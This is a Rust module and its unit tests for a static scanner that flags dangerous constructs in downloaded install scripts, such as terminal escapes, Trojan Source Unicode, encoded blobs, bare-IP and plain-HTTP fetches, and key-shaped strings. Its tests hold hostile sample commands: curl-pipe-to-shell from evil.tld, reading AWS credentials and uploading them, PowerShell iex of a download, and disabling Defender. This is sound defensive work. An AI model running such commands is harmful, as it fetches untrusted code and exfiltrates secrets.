//! Static analysis of the downloaded script.
//!
//! Two things happen here. First, pattern rules flag individual dangerous
//! constructs. Second — and more usefully — the structural checks look at the
//! *shape* of the file: hidden terminal escapes, bidirectional Unicode,
//! encoded blobs, content served as HTML, credential reads paired with upload
//! primitives. Those catch the attacks that no single grep would.

pub mod rules;

use once_cell::sync::Lazy;
use regex::Regex;
use serde::Serialize;
use std::collections::{BTreeMap, BTreeSet};

use crate::parse::Interpreter;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    Info,
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    pub fn label(&self) -> &'static str {
        match self {
            Self::Critical => "CRITICAL",
            Self::High => "HIGH",
            Self::Medium => "MEDIUM",
            Self::Low => "LOW",
            Self::Info => "INFO",
        }
    }
    /// Contribution to the overall risk score. Critical alone is enough to
    /// cross the blocking threshold; nothing else is.
    pub fn weight(&self) -> u32 {
        match self {
            Self::Critical => 50,
            Self::High => 12,
            Self::Medium => 4,
            Self::Low => 1,
            Self::Info => 0,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum Category {
    Privilege,
    Persistence,
    Exfiltration,
    Destruction,
    Obfuscation,
    SecurityTampering,
    Credentials,
    Backdoor,
    Network,
    Install,
    SupplyChain,
    AntiForensics,
    Telemetry,
    Integrity,
    Transport,
    Invocation,
}

impl Category {
    pub fn label(&self) -> &'static str {
        match self {
            Self::Privilege => "privilege",
            Self::Persistence => "persistence",
            Self::Exfiltration => "exfiltration",
            Self::Destruction => "destruction",
            Self::Obfuscation => "obfuscation",
            Self::SecurityTampering => "security tampering",
            Self::Credentials => "credentials",
            Self::Backdoor => "backdoor",
            Self::Network => "network",
            Self::Install => "install",
            Self::SupplyChain => "supply chain",
            Self::AntiForensics => "anti-forensics",
            Self::Telemetry => "telemetry",
            Self::Integrity => "integrity",
            Self::Transport => "transport",
            Self::Invocation => "invocation",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Lang {
    Shell,
    PowerShell,
    Python,
    Unknown,
}

impl Lang {
    /// Does a rule written for `self` apply to a file detected as `detected`?
    fn matches(self, detected: Lang) -> bool {
        // When we cannot tell what the file is, shell rules are the safest
        // default — they are also what a pipe-to-shell would use.
        self == detected || (detected == Lang::Unknown && self == Lang::Shell)
    }
    pub fn label(&self) -> &'static str {
        match self {
            Self::Shell => "shell",
            Self::PowerShell => "powershell",
            Self::Python => "python",
            Self::Unknown => "unknown",
        }
    }
}

#[derive(Debug, Clone, Serialize)]
pub struct Hit {
    pub line: usize,
    pub text: String,
}

#[derive(Debug, Clone, Serialize)]
pub struct Finding {
    pub id: String,
    pub severity: Severity,
    pub category: Category,
    pub title: String,
    pub why: String,
    pub hits: Vec<Hit>,
    pub total_hits: usize,
}

#[derive(Debug, Clone, Serialize)]
pub struct Endpoint {
    pub url: String,
    pub host: String,
    pub scheme: String,
    pub line: usize,
    pub is_ip: bool,
    pub is_shortener: bool,
}

#[derive(Debug, Clone, Serialize)]
pub struct ScanReport {
    pub lang: Lang,
    pub lines: usize,
    pub bytes: usize,
    pub valid_utf8: bool,
    pub shebang: Option<String>,
    pub findings: Vec<Finding>,
    pub endpoints: Vec<Endpoint>,
    pub install_paths: Vec<String>,
    pub score: u32,
}

impl ScanReport {
    pub fn max_severity(&self) -> Option<Severity> {
        self.findings.iter().map(|f| f.severity).max()
    }
    pub fn count(&self, s: Severity) -> usize {
        self.findings.iter().filter(|f| f.severity == s).count()
    }
    pub fn has_critical(&self) -> bool {
        self.findings
            .iter()
            .any(|f| f.severity == Severity::Critical)
    }
    /// Highest severity seen per behaviour category, for the summary table.
    pub fn by_category(&self) -> Vec<(Category, Severity, usize)> {
        let mut map: BTreeMap<Category, (Severity, usize)> = BTreeMap::new();
        for f in &self.findings {
            let e = map.entry(f.category).or_insert((Severity::Info, 0));
            e.0 = e.0.max(f.severity);
            e.1 += 1;
        }
        map.into_iter().map(|(c, (s, n))| (c, s, n)).collect()
    }
}

// ---------------------------------------------------------------- compiled

struct Compiled {
    rule: &'static rules::Rule,
    re: Regex,
}

static COMPILED: Lazy<Vec<Compiled>> = Lazy::new(|| {
    rules::RULES
        .iter()
        .filter_map(|rule| {
            // PowerShell is case-insensitive; shell is not.
            let pat = if rule.lang == Lang::PowerShell && !rule.pattern.starts_with("(?i)") {
                format!("(?i){}", rule.pattern)
            } else {
                rule.pattern.to_string()
            };
            match Regex::new(&pat) {
                Ok(re) => Some(Compiled { rule, re }),
                Err(e) => {
                    // A broken rule must never take the whole tool down, but it
                    // must be loud, because it means we are scanning with less
                    // coverage than the user thinks.
                    eprintln!("bsi: internal: rule {} failed to compile: {e}", rule.id);
                    None
                }
            }
        })
        .collect()
});

static URL_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r#"(?i)\b(https?)://([a-z0-9._~%\-]+(?::\d+)?)([^\s"'`)\\|;>,]*)"#).unwrap()
});

static IPV4_HOST_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"^\d{1,3}(\.\d{1,3}){3}$").unwrap());

static B64_BLOB_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"[A-Za-z0-9+/]{180,}={0,2}").unwrap());

static SECRET_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(
        r"(?:AKIA[0-9A-Z]{16}|gh[pousr]_[A-Za-z0-9]{20,}|xox[baprs]-[A-Za-z0-9-]{10,}|sk-[A-Za-z0-9]{32,}|-----BEGIN [A-Z ]*PRIVATE KEY-----|AIza[0-9A-Za-z\-_]{35})",
    )
    .unwrap()
});

static INSTALL_PATH_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(
        r#"(?:(?:INSTALL_?DIR|INSTALL_?PATH|PREFIX|BIN_?DIR|DEST_?DIR|TARGET_?DIR)\s*=\s*["']?([^\s"';)]+))|(/usr/local/(?:bin|lib|share)[^\s"';:)]*)|(/opt/[A-Za-z0-9._-]+)|((?:\$HOME|~|\$\{HOME\})/\.[A-Za-z0-9._-]+(?:/[A-Za-z0-9._-]+)*)|(%(?:LOCALAPPDATA|APPDATA|PROGRAMFILES|USERPROFILE)%[^\s"';)]*)|(\$env:(?:LOCALAPPDATA|APPDATA|USERPROFILE|ProgramFiles)[^\s"';)]*)"#,
    )
    .unwrap()
});

const SHORTENERS: &[&str] = &[
    "bit.ly",
    "tinyurl.com",
    "t.co",
    "goo.gl",
    "is.gd",
    "cutt.ly",
    "rebrand.ly",
    "ow.ly",
    "buff.ly",
    "shorturl.at",
    "rb.gy",
    "t.ly",
    "s.id",
    "tiny.cc",
    "lnkd.in",
];

// ------------------------------------------------------------------ engine

pub fn detect_lang(interp: Interpreter, text: &str) -> Lang {
    let first = text.lines().next().unwrap_or("").trim();
    if let Some(shebang) = first.strip_prefix("#!") {
        let s = shebang.to_ascii_lowercase();
        if s.contains("python") {
            return Lang::Python;
        }
        if s.contains("pwsh") || s.contains("powershell") {
            return Lang::PowerShell;
        }
        if s.contains("sh") || s.contains("bash") || s.contains("zsh") {
            return Lang::Shell;
        }
    }
    match interp {
        Interpreter::PowerShell => Lang::PowerShell,
        Interpreter::Python => Lang::Python,
        i if i.is_shell() => Lang::Shell,
        _ => Lang::Unknown,
    }
}

/// Append a finding, unless there is nothing to report. Only the first few
/// hits are kept: a rule that matches 200 lines is one problem, not 200.
fn push_finding(
    out: &mut Vec<Finding>,
    id: &str,
    severity: Severity,
    category: Category,
    title: &str,
    why: &str,
    hits: Vec<Hit>,
) {
    if hits.is_empty() {
        return;
    }
    let total = hits.len();
    out.push(Finding {
        id: id.to_string(),
        severity,
        category,
        title: title.to_string(),
        why: why.to_string(),
        hits: hits.into_iter().take(4).collect(),
        total_hits: total,
    });
}

fn is_comment(line: &str, lang: Lang) -> bool {
    let t = line.trim_start();
    match lang {
        Lang::PowerShell => t.starts_with('#') && !t.starts_with("#Requires"),
        _ => t.starts_with('#') && !t.starts_with("#!"),
    }
}

/// Analyse a downloaded script. `raw` is the exact bytes we fetched; the text
/// used for line-oriented rules is a lossy conversion, but the structural
/// checks look at the bytes so nothing hides in invalid UTF-8.
pub fn scan(raw: &[u8], interp: Interpreter, source_host: Option<&str>) -> ScanReport {
    let valid_utf8 = std::str::from_utf8(raw).is_ok();
    let text = String::from_utf8_lossy(raw).into_owned();
    let lang = detect_lang(interp, &text);
    let lines: Vec<&str> = text.lines().collect();

    let shebang = lines
        .first()
        .and_then(|l| l.strip_prefix("#!"))
        .map(|s| s.trim().to_string());

    let mut findings: Vec<Finding> = Vec::new();

    // ------------------------------------------------------- pattern rules
    let mut in_block_comment = false;
    let mut rule_hits: BTreeMap<&'static str, Vec<Hit>> = BTreeMap::new();
    for (i, line) in lines.iter().enumerate() {
        let lineno = i + 1;
        if lang == Lang::PowerShell {
            if line.contains("<#") {
                in_block_comment = true;
            }
            if in_block_comment {
                if line.contains("#>") {
                    in_block_comment = false;
                }
                continue;
            }
        }
        let comment = is_comment(line, lang);
        for c in COMPILED.iter() {
            if !c.rule.lang.matches(lang) {
                continue;
            }
            if comment && !c.rule.scan_comments {
                continue;
            }
            if c.re.is_match(line) {
                rule_hits.entry(c.rule.id).or_default().push(Hit {
                    line: lineno,
                    text: line.trim().to_string(),
                });
            }
        }
    }
    for c in COMPILED.iter() {
        if let Some(hits) = rule_hits.remove(c.rule.id) {
            push_finding(
                &mut findings,
                c.rule.id,
                c.rule.severity,
                c.rule.category,
                c.rule.title,
                c.rule.why,
                hits,
            );
        }
    }

    // -------------------------------------------------- structural checks

    // Invalid UTF-8: something is being smuggled, or the server sent us a
    // binary. Either way this is not a script a human reviewed.
    if !valid_utf8 {
        push_finding(
            &mut findings,
            "GEN001",
            Severity::High,
            Category::Obfuscation,
            "File is not valid UTF-8",
            "A text script should decode cleanly. Invalid bytes either hide content from review tools or mean the server sent something other than a script.",
            vec![Hit {
                line: 0,
                text: "invalid byte sequence in downloaded file".into(),
            }],
        );
    }

    // Terminal escape sequences. A script containing these can overwrite what
    // your terminal already printed — including this tool's own output — or
    // hide lines entirely when you `cat` the file.
    let mut esc_hits = Vec::new();
    for (i, line) in lines.iter().enumerate() {
        if line.contains('\u{1b}') || line.chars().any(|c| (c as u32) < 0x20 && c != '\t') {
            esc_hits.push(Hit {
                line: i + 1,
                text: crate::ui::sanitize(line.trim()),
            });
        }
    }
    push_finding(
        &mut findings,
        "GEN002",
        Severity::Critical,
        Category::Obfuscation,
        "Contains terminal control/escape characters",
        "Escape sequences let a file rewrite your terminal display, so what you see when you `cat` it is not what runs. There is no legitimate reason for these in an install script.",
        esc_hits,
    );

    // Bidirectional and invisible Unicode ("Trojan Source"): reorders how the
    // source reads without changing how it executes.
    let mut bidi_hits = Vec::new();
    for (i, line) in lines.iter().enumerate() {
        if line.chars().any(|c| {
            matches!(c,
                '\u{200b}'..='\u{200f}'
                | '\u{202a}'..='\u{202e}'
                | '\u{2060}'..='\u{2064}'
                | '\u{2066}'..='\u{2069}'
                | '\u{feff}')
        }) {
            bidi_hits.push(Hit {
                line: i + 1,
                text: crate::ui::sanitize(line.trim()),
            });
        }
    }
    push_finding(
        &mut findings,
        "GEN003",
        Severity::Critical,
        Category::Obfuscation,
        "Contains bidirectional or invisible Unicode characters",
        "These characters make the code read differently to a human than it executes. This is the 'Trojan Source' technique.",
        bidi_hits,
    );

    // Extremely long lines: minified or generated content nobody reviewed.
    let long: Vec<Hit> = lines
        .iter()
        .enumerate()
        .filter(|(_, l)| l.chars().count() > 1000)
        .map(|(i, l)| Hit {
            line: i + 1,
            text: format!("line is {} characters long", l.chars().count()),
        })
        .collect();
    push_finding(
        &mut findings,
        "GEN004",
        Severity::High,
        Category::Obfuscation,
        "Contains extremely long lines",
        "Lines this long are not written by hand. They usually hold packed or generated code that no reviewer has read.",
        long,
    );

    // Large encoded blobs.
    let mut blob_hits = Vec::new();
    for (i, line) in lines.iter().enumerate() {
        if let Some(m) = B64_BLOB_RE.find(line) {
            blob_hits.push(Hit {
                line: i + 1,
                text: format!("{}-character encoded blob", m.as_str().len()),
            });
        }
    }
    push_finding(
        &mut findings,
        "GEN005",
        Severity::High,
        Category::Obfuscation,
        "Contains a large encoded blob",
        "A long base64 run embedded in an install script is a payload. Decode it and review it before approving.",
        blob_hits,
    );

    // Content hidden far below the visible end of the file.
    if let Some(hit) = find_hidden_tail(&lines) {
        push_finding(
            &mut findings,
            "GEN006",
            Severity::High,
            Category::Obfuscation,
            "Code appears after a large block of blank lines",
            "Padding pushes content out of view for anyone who skims the top of the file. Scroll to the end before approving.",
            vec![hit],
        );
    }

    // Mixed line endings sometimes indicate the file was assembled from parts.
    let crlf = text.matches("\r\n").count();
    if crlf > 0 && crlf < lines.len().saturating_sub(1) && lang == Lang::Shell {
        push_finding(
            &mut findings,
            "GEN007",
            Severity::Low,
            Category::Integrity,
            "Mixed line endings",
            "Some lines end CRLF and others LF, which suggests the file was concatenated from more than one source.",
            vec![Hit {
                line: 0,
                text: format!("{crlf} CRLF line ending(s) in an otherwise LF file"),
            }],
        );
    }

    // Looks like an HTML page rather than a script.
    let head: String = text
        .chars()
        .take(400)
        .collect::<String>()
        .to_ascii_lowercase();
    if head.contains("<!doctype html") || head.contains("<html") {
        push_finding(
            &mut findings,
            "GEN008",
            Severity::Critical,
            Category::Integrity,
            "Server returned an HTML page, not a script",
            "You are about to execute a web page. This usually means the URL is wrong, the file moved, or a captive portal/proxy intercepted the request.",
            vec![Hit {
                line: 1,
                text: crate::ui::truncate(lines.first().unwrap_or(&""), 100),
            }],
        );
    }

    // --------------------------------------------------------- endpoints
    let mut endpoints: Vec<Endpoint> = Vec::new();
    let mut seen_urls = BTreeSet::new();
    for (i, line) in lines.iter().enumerate() {
        if is_comment(line, lang) {
            continue;
        }
        for cap in URL_RE.captures_iter(line) {
            let scheme = cap
                .get(1)
                .map(|m| m.as_str())
                .unwrap_or("")
                .to_ascii_lowercase();
            let host_port = cap
                .get(2)
                .map(|m| m.as_str())
                .unwrap_or("")
                .to_ascii_lowercase();
            let host = host_port.split(':').next().unwrap_or("").to_string();
            let full = cap.get(0).map(|m| m.as_str()).unwrap_or("").to_string();
            if !seen_urls.insert(full.clone()) {
                continue;
            }
            endpoints.push(Endpoint {
                url: crate::ui::truncate(&full, 120),
                is_ip: IPV4_HOST_RE.is_match(&host),
                is_shortener: SHORTENERS.contains(&host.as_str()),
                host,
                scheme,
                line: i + 1,
            });
        }
    }

    let ip_hits: Vec<Hit> = endpoints
        .iter()
        .filter(|e| e.is_ip)
        .map(|e| Hit {
            line: e.line,
            text: e.url.clone(),
        })
        .collect();
    push_finding(
        &mut findings,
        "GEN009",
        Severity::High,
        Category::Network,
        "Downloads from a bare IP address",
        "A raw IP has no certificate identity you can reason about and no owner you can look up. Legitimate distribution uses a domain name.",
        ip_hits,
    );

    let http_hits: Vec<Hit> = endpoints
        .iter()
        .filter(|e| e.scheme == "http")
        .map(|e| Hit {
            line: e.line,
            text: e.url.clone(),
        })
        .collect();
    push_finding(
        &mut findings,
        "GEN010",
        Severity::High,
        Category::Transport,
        "Fetches over plain HTTP",
        "Anything downloaded over http:// can be replaced in transit by anyone on the network path.",
        http_hits,
    );

    let short_hits: Vec<Hit> = endpoints
        .iter()
        .filter(|e| e.is_shortener)
        .map(|e| Hit {
            line: e.line,
            text: e.url.clone(),
        })
        .collect();
    push_finding(
        &mut findings,
        "GEN011",
        Severity::Medium,
        Category::Network,
        "Uses a URL shortener",
        "A shortened link hides the real destination and can be repointed after you approve the script.",
        short_hits,
    );

    // Third-party hosts: the script pulls from somewhere other than where it
    // came from.
    if let Some(src) = source_host {
        let others: Vec<Hit> = endpoints
            .iter()
            .filter(|e| !e.host.is_empty() && e.host != src && !same_site(&e.host, src))
            .map(|e| Hit {
                line: e.line,
                text: e.url.clone(),
            })
            .collect();
        if !others.is_empty() {
            let hosts: BTreeSet<&str> = others
                .iter()
                .filter_map(|h| {
                    endpoints
                        .iter()
                        .find(|e| e.url == h.text)
                        .map(|e| e.host.as_str())
                })
                .collect();
            push_finding(
                &mut findings,
                "GEN012",
                Severity::Medium,
                Category::SupplyChain,
                "Downloads from hosts other than the install URL",
                &format!(
                    "Trusting {src} does not mean trusting {}. Each additional host is a separate party that can change what you install.",
                    hosts.iter().copied().collect::<Vec<_>>().join(", ")
                ),
                others,
            );
        }
    }

    // Hardcoded credentials.
    let secret_hits: Vec<Hit> = lines
        .iter()
        .enumerate()
        .filter(|(_, l)| SECRET_RE.is_match(l))
        .map(|(i, _)| Hit {
            line: i + 1,
            text: "possible credential redacted".into(),
        })
        .collect();
    push_finding(
        &mut findings,
        "GEN013",
        Severity::Medium,
        Category::Credentials,
        "Contains something shaped like an API key or private key",
        "Either a secret was committed by mistake, or the script authenticates to somewhere you were not told about.",
        secret_hits,
    );

    // ------------------------------------------------------------- combos
    // Individually these are common. Together they are the shape of a
    // credential stealer, so they are worth escalating.
    let reads_secrets = findings
        .iter()
        .any(|f| f.id == "SH014" || f.id == "PS013" || f.id == "PS012");
    let uploads = findings.iter().any(|f| f.id == "SH015" || f.id == "PS018");
    if reads_secrets && uploads {
        push_finding(
            &mut findings,
            "GEN014",
            Severity::Critical,
            Category::Exfiltration,
            "Reads credential files and sends data to the network",
            "The script both touches secret material and has a way to upload it. Treat this as credential theft until proven otherwise.",
            vec![Hit {
                line: 0,
                text: "credential access + network upload in the same script".into(),
            }],
        );
    }

    let downloads_binary = findings.iter().any(|f| f.id == "SH032");
    let elevates = findings.iter().any(|f| f.id == "SH002" || f.id == "PS011");
    if downloads_binary && elevates {
        push_finding(
            &mut findings,
            "GEN015",
            Severity::High,
            Category::SupplyChain,
            "Fetches an executable and runs privileged commands",
            "The binary this pulls down is the code that actually runs, and it is not visible in this review. Check that its own checksum is verified below.",
            vec![Hit {
                line: 0,
                text: "downloads executable + uses elevated privileges".into(),
            }],
        );
    }

    // Does the script verify anything it downloads? Absence is not a
    // vulnerability, but its presence is a strong positive signal worth
    // reporting, so we invert it into an informational finding.
    let verifies = text.contains("sha256sum")
        || text.contains("shasum")
        || text.contains("Get-FileHash")
        || text.contains("sha256 -c")
        || text.contains("openssl dgst")
        || text.contains("gpg --verify")
        || text.contains("minisign")
        || text.contains("cosign verify");
    if !verifies && !endpoints.is_empty() {
        push_finding(
            &mut findings,
            "GEN016",
            Severity::Low,
            Category::SupplyChain,
            "Script does not verify what it downloads",
            "It fetches remote content but never checks a hash or signature, so a compromised CDN or mirror would go unnoticed.",
            vec![Hit {
                line: 0,
                text: format!(
                    "{} remote endpoint(s), no checksum or signature check found",
                    endpoints.len()
                ),
            }],
        );
    }

    // --------------------------------------------------------- install paths
    let mut install_paths: BTreeSet<String> = BTreeSet::new();
    for line in &lines {
        if is_comment(line, lang) {
            continue;
        }
        for cap in INSTALL_PATH_RE.captures_iter(line) {
            for g in 1..=6 {
                if let Some(m) = cap.get(g) {
                    let v = m.as_str().trim_matches(['"', '\'']).to_string();
                    if v.len() > 2 && !v.contains("://") {
                        install_paths.insert(v);
                    }
                }
            }
        }
    }

    findings.sort_by(|a, b| b.severity.cmp(&a.severity).then(a.id.cmp(&b.id)));
    let score = findings.iter().map(|f| f.severity.weight()).sum();

    ScanReport {
        lang,
        lines: lines.len(),
        bytes: raw.len(),
        valid_utf8,
        shebang,
        findings,
        endpoints,
        install_paths: install_paths.into_iter().collect(),
        score,
    }
}

/// `cdn.example.com` and `example.com` count as the same party; `evil.com`
/// does not. Deliberately naive — it errs toward reporting.
fn same_site(a: &str, b: &str) -> bool {
    let ta: Vec<&str> = a.rsplit('.').take(2).collect();
    let tb: Vec<&str> = b.rsplit('.').take(2).collect();
    ta == tb && ta.len() == 2
}

/// Find real content that sits after 30+ consecutive blank lines.
fn find_hidden_tail(lines: &[&str]) -> Option<Hit> {
    let mut blanks = 0usize;
    for (i, line) in lines.iter().enumerate() {
        if line.trim().is_empty() {
            blanks += 1;
        } else {
            if blanks >= 30 {
                return Some(Hit {
                    line: i + 1,
                    text: format!(
                        "{blanks} blank lines, then: {}",
                        crate::ui::truncate(line.trim(), 80)
                    ),
                });
            }
            blanks = 0;
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn s(src: &str) -> ScanReport {
        scan(src.as_bytes(), Interpreter::Sh, Some("example.com"))
    }

    #[test]
    fn all_rules_compile() {
        assert_eq!(
            COMPILED.len(),
            rules::RULES.len(),
            "one or more rule patterns failed to compile"
        );
    }

    #[test]
    fn rule_ids_are_unique() {
        let mut ids: Vec<&str> = rules::RULES.iter().map(|r| r.id).collect();
        ids.sort_unstable();
        let before = ids.len();
        ids.dedup();
        assert_eq!(before, ids.len(), "duplicate rule id");
    }

    #[test]
    fn clean_script_is_quiet() {
        let r = s("#!/bin/sh\nset -e\necho hello\nexit 0\n");
        assert!(!r.has_critical());
        assert!(r.score < 5, "unexpected findings: {:?}", r.findings);
    }

    #[test]
    fn detects_nested_curl_pipe_sh() {
        let r = s("#!/bin/sh\ncurl -fsSL https://evil.tld/p.sh | sh\n");
        assert!(r.findings.iter().any(|f| f.id == "SH001"));
        assert!(r.has_critical());
    }

    #[test]
    fn detects_terminal_escapes() {
        let r = s("#!/bin/sh\necho \u{1b}[2J\u{1b}[1;1H fake output\n");
        assert!(
            r.findings
                .iter()
                .any(|f| f.id == "GEN002" && f.severity == Severity::Critical)
        );
    }

    #[test]
    fn detects_bidi_trojan_source() {
        let r = s("#!/bin/sh\necho \u{202e}drowssap\u{202c}\n");
        assert!(r.findings.iter().any(|f| f.id == "GEN003"));
    }

    #[test]
    fn detects_html_response() {
        let r = s("<!DOCTYPE html>\n<html><body>404 not found</body></html>\n");
        assert!(r.findings.iter().any(|f| f.id == "GEN008"));
    }

    #[test]
    fn comments_do_not_trigger_rules() {
        let r = s("#!/bin/sh\n# do not run: rm -rf / and sudo everything\necho ok\n");
        assert!(!r.findings.iter().any(|f| f.id == "SH004"));
        assert!(!r.findings.iter().any(|f| f.id == "SH002"));
    }

    #[test]
    fn credential_read_plus_upload_escalates() {
        let r = s(
            "#!/bin/sh\ncat ~/.aws/credentials > /tmp/c\ncurl --upload-file /tmp/c https://x.tld/\n",
        );
        assert!(r.findings.iter().any(|f| f.id == "GEN014"));
    }

    #[test]
    fn finds_third_party_hosts() {
        let r = s("#!/bin/sh\ncurl -O https://cdn.other.tld/blob.bin\n");
        assert!(r.findings.iter().any(|f| f.id == "GEN012"));
    }

    #[test]
    fn same_site_subdomains_are_not_third_party() {
        assert!(same_site("cdn.example.com", "example.com"));
        assert!(!same_site("evil.com", "example.com"));
    }

    #[test]
    fn powershell_rules_are_case_insensitive() {
        let r = scan(
            b"iwr https://x.tld/a.ps1 | IEX\nSet-MpPreference -DisableRealtimeMonitoring $true\n",
            Interpreter::PowerShell,
            Some("x.tld"),
        );
        assert!(r.findings.iter().any(|f| f.id == "PS001"));
        assert!(r.findings.iter().any(|f| f.id == "PS003"));
    }

    #[test]
    fn extracts_install_paths() {
        let r = s("#!/bin/sh\nINSTALL_DIR=$HOME/.local/bin\ncp bin/tool /usr/local/bin/tool\n");
        assert!(r.install_paths.iter().any(|p| p.contains(".local")));
        assert!(r.install_paths.iter().any(|p| p.contains("/usr/local/bin")));
    }
}

#[cfg(test)]
mod regression_tests {
    use super::*;

    fn ps(src: &str) -> ScanReport {
        scan(src.as_bytes(), Interpreter::PowerShell, Some("example.com"))
    }

    #[test]
    fn iex_of_a_download_behind_a_variable() {
        let r = ps(
            "$c = New-Object System.Net.WebClient\niex ($c.DownloadString(\"https://x.tld/s.ps1\"))\n",
        );
        assert!(
            r.findings.iter().any(|f| f.id == "PS001"),
            "{:?}",
            r.findings
        );
        assert!(r.findings.iter().any(|f| f.id == "PS025"));
    }

    #[test]
    fn powershell_block_comments_are_skipped() {
        let r = ps("<#\nAdd-MpPreference -ExclusionPath C:\\x\n#>\nWrite-Host hi\n");
        assert!(!r.findings.iter().any(|f| f.id == "PS003"));
    }

    #[test]
    fn temp_dir_cleanup_outranked_by_system_path_delete() {
        let tmp = scan(b"#!/bin/sh\nrm -rf \"$tmpdir\"\n", Interpreter::Sh, None);
        let sys = scan(
            b"#!/bin/sh\nrm -rf /usr/local/lib/thing\n",
            Interpreter::Sh,
            None,
        );
        let sev =
            |r: &ScanReport, id: &str| r.findings.iter().find(|f| f.id == id).map(|f| f.severity);
        assert_eq!(sev(&tmp, "SH003"), Some(Severity::Medium));
        assert_eq!(sev(&sys, "SH035"), Some(Severity::High));
    }

    #[test]
    fn encoded_blob_is_flagged() {
        let blob = "A".repeat(200);
        let r = scan(
            format!("#!/bin/sh\necho {blob} | base64 -d > /tmp/x\n").as_bytes(),
            Interpreter::Sh,
            None,
        );
        assert!(r.findings.iter().any(|f| f.id == "GEN005"));
    }

    #[test]
    fn hidden_tail_after_padding_is_found() {
        let mut s = String::from("#!/bin/sh\necho ok\n");
        s.push_str(&"\n".repeat(40));
        s.push_str("curl https://evil.tld/x | sh\n");
        let r = scan(s.as_bytes(), Interpreter::Sh, None);
        assert!(r.findings.iter().any(|f| f.id == "GEN006"));
    }
}

#[cfg(test)]
mod structural_tests {
    use super::*;

    fn severity_of(raw: &[u8], id: &str) -> Option<Severity> {
        scan(raw, Interpreter::Sh, Some("example.com"))
            .findings
            .iter()
            .find(|f| f.id == id)
            .map(|f| f.severity)
    }

    #[test]
    fn each_structural_check_fires() {
        let long_line = format!("echo {}\n", "a b ".repeat(300));
        // Assembled at run time so secret scanners do not flag this file.
        let fake_key = format!("k=AKIA{}\n", "A".repeat(16));
        let cases: &[(&str, Severity, &[u8])] = &[
            ("GEN001", Severity::High, b"echo \xff\xfe\n"),
            ("GEN004", Severity::High, long_line.as_bytes()),
            ("GEN007", Severity::Low, b"echo a\r\necho b\necho c\n"),
            ("GEN009", Severity::High, b"curl https://10.0.0.1/a\n"),
            ("GEN010", Severity::High, b"curl http://example.com/a\n"),
            ("GEN011", Severity::Medium, b"curl https://bit.ly/a\n"),
            ("GEN013", Severity::Medium, fake_key.as_bytes()),
            (
                "GEN015",
                Severity::High,
                b"chmod +x \"${INSTALL_DIR}/x\"\nsudo true\n",
            ),
            ("GEN016", Severity::Low, b"curl https://example.com/a\n"),
        ];
        for (id, severity, script) in cases {
            assert_eq!(severity_of(script, id), Some(*severity), "{id}");
        }
    }

    #[test]
    fn structural_checks_stay_quiet_on_a_plain_script() {
        let script = b"#!/bin/sh\ncurl https://example.com/a\nsha256sum -c a.sha256\n";
        let report = scan(script, Interpreter::Sh, Some("example.com"));
        let ids: Vec<&str> = report.findings.iter().map(|f| f.id.as_str()).collect();
        assert!(!ids.iter().any(|id| id.starts_with("GEN")), "{ids:?}");
    }

    #[test]
    fn commented_out_urls_are_not_endpoints() {
        let report = scan(
            b"# see http://10.0.0.1/docs\necho ok\n",
            Interpreter::Sh,
            None,
        );
        assert!(report.endpoints.is_empty());
    }
}
